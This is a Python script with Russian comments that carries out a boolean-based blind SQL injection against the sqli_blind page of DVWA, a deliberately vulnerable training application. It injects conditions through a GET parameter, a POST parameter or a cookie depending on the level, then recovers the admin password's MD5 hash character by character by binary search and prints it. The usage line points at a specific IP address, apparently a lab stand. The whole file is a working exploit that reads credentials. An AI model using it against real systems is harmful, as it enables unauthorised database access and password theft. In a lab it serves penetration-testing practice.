#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""R37: побайтовое извлечение пароля admin из DVWA sqli_blind.

Подтверждает эксплуатацию, а не только наличие различия ответов: скрипт
восстанавливает длину и символы MD5-хеша пароля через boolean-based
инъекцию и печатает результат.

    python3 blind_extract.py http://194.247.183.45:8081 /tmp/cs_c_jar.golden [high]

Уровни:
  low    — id в GET-параметре;
  medium — id в POST-параметре;
  high   — id в cookie (по умолчанию, как на стенде).
"""
import re
import sys
import time
import urllib.parse
import urllib.request

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8081"
JAR = sys.argv[2] if len(sys.argv) > 2 else "/tmp/cs_c_jar.golden"
LEVEL = sys.argv[3] if len(sys.argv) > 3 else "high"
PATH = "/vulnerabilities/sqli_blind/"
TRUE_MARK = "User ID exists in the database."
FALSE_MARK = "MISSING"
DELAY = 0.05


def load_cookies(path):
    out = {}
    with open(path, encoding="utf-8") as f:
        for line in f:
            if line.startswith("#") or not line.strip():
                continue
            parts = line.rstrip("\n").split("\t")
            if len(parts) >= 7:
                out[parts[5]] = parts[6]
    return out


COOKIES = load_cookies(JAR)


def request(payload):
    """Один запрос с внедрённым условием; True — условие истинно."""
    if LEVEL == "high":
        cookies = dict(COOKIES)
        cookies["id"] = payload
        req = urllib.request.Request(BASE + PATH)
        req.add_header("Cookie", "; ".join("%s=%s" % kv for kv in cookies.items()))
    elif LEVEL == "medium":
        body = urllib.parse.urlencode({"id": payload, "Submit": "Submit"}).encode()
        req = urllib.request.Request(BASE + PATH, data=body)
        req.add_header("Cookie", "; ".join("%s=%s" % kv for kv in COOKIES.items()))
    else:
        url = BASE + PATH + "?" + urllib.parse.urlencode(
            {"id": payload, "Submit": "Submit"})
        req = urllib.request.Request(url)
        req.add_header("Cookie", "; ".join("%s=%s" % kv for kv in COOKIES.items()))
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            text = r.read().decode("utf-8", "replace")
    except Exception:  # noqa: BLE001
        text = ""
    time.sleep(DELAY)
    return TRUE_MARK in text and FALSE_MARK not in text


def cond(expr):
    """Оборачивает SQL-условие в payload под текущий уровень."""
    if LEVEL == "high":
        return "1' AND (%s)-- -" % expr
    if LEVEL == "medium":
        return "1 AND (%s)" % expr
    return "1' AND (%s)-- -" % expr


def length_of(expr, limit=64):
    lo, hi = 0, limit
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if request(cond("length((%s))>=%d" % (expr, mid))):
            lo = mid
        else:
            hi = mid - 1
    return lo


def char_at(expr, pos):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if request(cond("ascii(substr((%s),%d,1))>%d" % (expr, pos, mid))):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def main():
    if not request(cond("1=1")):
        print("НЕТ_РАЗЛИЧИЯ: baseline не подтверждён (проверь jar и уровень)")
        return 2
    if request(cond("1=2")):
        print("НЕТ_РАЗЛИЧИЯ: ложное условие тоже истинно")
        return 2
    expr = "select password from users where user='admin'"
    n = length_of(expr)
    print("длина хеша: %d" % n)
    out = []
    for i in range(1, n + 1):
        ch = char_at(expr, i)
        out.append(ch)
        print("  %2d/%d %s" % (i, n, "".join(out)), flush=True)
    value = "".join(out)
    print("admin:%s" % value)
    ok = bool(re.fullmatch(r"[a-f0-9]{32}", value))
    print("ФОРМАТ_MD5=%s" % ok)
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
